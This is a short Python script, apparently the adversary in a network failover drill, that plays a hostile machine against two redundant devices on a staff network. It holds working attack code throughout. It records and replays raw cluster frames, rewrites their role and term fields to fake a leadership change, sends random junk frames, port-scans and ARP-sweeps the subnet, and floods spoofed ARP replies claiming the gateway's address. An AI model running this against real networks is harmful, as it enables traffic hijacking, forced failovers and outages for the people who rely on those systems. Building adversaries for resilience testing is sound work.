"""A hostile computer on the staff network, against the two devices of the drill."""
import json, os, random, select, socket, struct, sys, time

MINE = open("/sys/class/net/staff0/address").read().strip()
FRAME, ALL = 0x88B5, b"\xff" * 6
line = socket.socket(socket.AF_PACKET, socket.SOCK_DGRAM, socket.htons(FRAME))
line.bind(("staff0", FRAME))
send = lambda data: line.sendto(data, ("staff0", FRAME, 0, 1, ALL))


def arp(kind, mac, ip, to_ip):
    return struct.pack("!HHBBH6s4s6s4s", 1, 0x0800, 6, 4, kind, mac, socket.inet_aton(ip), ALL if kind == 2 else b"\0" * 6, socket.inet_aton(to_ip))


def talk():
    recorded, senders, end = [], set(), time.time() + 4
    while time.time() < end:
        if select.select([line], [], [], 0.2)[0]:
            data, sender = line.recvfrom(2048)
            recorded.append(data)
            senders.add(sender[4].hex(":"))
    end = time.time() + 6
    while time.time() < end:
        old = random.choice(recorded)
        body = old[32:].replace(b'"role":"active"', b'"role":"gone"').replace(b'"role":"spare"', b'"role":"active"').replace(b'"term":', b'"term":9')
        for data in (old, os.urandom(32) + body, old[:32] + body, os.urandom(random.randint(0, 1500))):
            try:
                send(data)
            except OSError:
                pass
    opened = []
    for port in (5432, 5480, 5481, 51830):
        for address in ("10.10.40.1", "169.254.212.1", "169.254.212.2", "169.254.213.1", "169.254.213.2"):
            try:
                socket.create_connection((address, port), 0.3).close()
                opened.append(f"{address}:{port}")
            except OSError:
                pass
    # The one that serves may answer. The other one may not, whatever it is asked.
    ask = socket.socket(socket.AF_PACKET, socket.SOCK_DGRAM, socket.htons(0x0806))
    ask.bind(("staff0", 0x0806))
    answers = {}
    for last in range(1, 255):
        ask.sendto(arp(1, bytes.fromhex(MINE.replace(":", "")), "10.10.40.50", f"10.10.40.{last}"), ("staff0", 0x0806, 0, 1, ALL))
        while select.select([ask], [], [], 0.004)[0]:
            data, sender = ask.recvfrom(64)
            if data[6:8] == b"\0\2":
                answers[socket.inet_ntoa(data[14:18])] = sender[4].hex(":")
    gateway = answers.get("10.10.40.1")
    spare = [ip for ip, mac in answers.items() if mac in senders - {gateway}]
    print(json.dumps({"recorded": len(recorded), "senders": len(senders), "open": opened, "spare": spare}))


def claim():
    """Answers for the gateway's address, all the time."""
    out = socket.socket(socket.AF_PACKET, socket.SOCK_DGRAM, socket.htons(0x0806))
    end = time.time() + 12
    while time.time() < end:
        out.sendto(arp(2, bytes.fromhex(MINE.replace(":", "")), "10.10.40.1", "0.0.0.0"), ("staff0", 0x0806, 0, 1, ALL))
        time.sleep(0.01)


{"talk": talk, "claim": claim}[sys.argv[1]]()
